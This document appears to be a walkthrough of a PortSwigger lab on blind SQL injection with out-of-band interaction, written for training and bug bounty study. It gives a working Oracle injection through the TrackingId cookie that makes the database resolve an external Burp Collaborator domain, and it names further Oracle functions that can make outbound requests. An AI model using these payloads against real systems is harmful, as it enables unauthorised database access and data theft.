## Lab Goal

Exploit a **Blind SQL Injection** vulnerability to force the database server to perform a **DNS lookup** to **Burp Collaborator**, proving that arbitrary SQL is being executed.

---

# Vulnerability

The application uses a **TrackingId** cookie for analytics.

Example:

```http
Cookie: TrackingId=xxxxxxxx
```

The cookie value is concatenated into a backend SQL query.

Unlike previous SQLi labs:

- No SQL errors are displayed.
- No data is returned.
- No visible response differences.
- No timing differences.

The only way to confirm SQL execution is through an **Out-of-Band (OAST)** interaction.

---

# Initial Testing

Tried several SQL Injection techniques:

- Time-Based SQL Injection
- UNION SQL Injection
- Error-Based SQL Injection

All returned the same response.

This indicates that:

- The application is executing the query.
- The output is completely blind.
- An external interaction is required.

---

# Burp Collaborator

Open:

```
Burp → Burp Collaborator
```

Click:

```
Copy to clipboard
```

Example generated domain:

```text
rpkdfcwn7mretrlekq3do3on4ea5yvmk.oastify.com
```

This domain is monitored by Burp Collaborator for:

- DNS lookups
- HTTP requests
- SMTP requests

---

# Exploitation

Oracle provides networking packages that can perform DNS lookups.

Payload:

```sql
'||(
SELECT UTL_INADDR.GET_HOST_ADDRESS(
'rpkdfcwn7mretrlekq3do3on4ea5yvmk.oastify.com'
)
FROM dual
)||'
```

Send the request using **Burp Repeater**.

---

# Verify the Interaction

Return to Burp Collaborator.

Click:

```
Poll now
```

Burp Collaborator received:

```text
DNS Lookup (Type A)
```

This confirms that:

- The SQL Injection was successfully executed.
- The Oracle database performed an external DNS lookup.
- The application is vulnerable to Out-of-Band SQL Injection.

The lab is solved.

---

# Why It Works

Oracle executes:

```sql
UTL_INADDR.GET_HOST_ADDRESS(hostname)
```

This function resolves the supplied hostname.

For example:

```sql
UTL_INADDR.GET_HOST_ADDRESS(
'example.oastify.com'
)
```

Oracle sends a DNS request to:

```
example.oastify.com
```

Burp Collaborator records the interaction.

Even though the application never returns SQL output, the external DNS lookup proves that attacker-controlled SQL executed successfully.

---

# Attack Workflow

```text
Find SQL Injection
        |
        v
No Errors
No Output
No Timing Differences
        |
        v
Use Burp Collaborator
        |
        v
Generate Unique Collaborator Domain
        |
        v
Inject Oracle Networking Function
        |
        v
Oracle Performs DNS Lookup
        |
        v
Burp Collaborator Receives Interaction
        |
        v
SQL Injection Confirmed
```

---

# Oracle Function Used

Resolve hostname:

```sql
UTL_INADDR.GET_HOST_ADDRESS()
```

Oracle dummy table:

```sql
dual
```

---

# Burp Tools Used

- Burp Repeater
- Burp Collaborator

---

# Bug Bounty Notes

Out-of-Band SQL Injection is useful when:

- No reflected data
- No SQL errors
- No timing differences
- Blind SQL Injection cannot be exploited using normal techniques

Burp Collaborator can detect:

- DNS interactions
- HTTP requests
- SMTP requests

Oracle networking functions commonly encountered:

```sql
UTL_INADDR.GET_HOST_ADDRESS()
```

```sql
UTL_HTTP.REQUEST()
```

```sql
DBMS_LDAP.INIT()
```

---

# Payload Used

```sql
'||(
SELECT UTL_INADDR.GET_HOST_ADDRESS(
'YOUR-COLLABORATOR-ID.oastify.com'
)
FROM dual
)||'
```

---

# Key Learning Points

- Out-of-Band (OAST) SQL Injection does not rely on response content.
- DNS interactions can confirm successful SQL execution.
- Burp Collaborator is an essential tool for detecting OAST vulnerabilities.
- Oracle networking packages can be abused to trigger external requests.

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Out-of-Band (OAST) Interaction

**Database:** Oracle

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with out-of-band interaction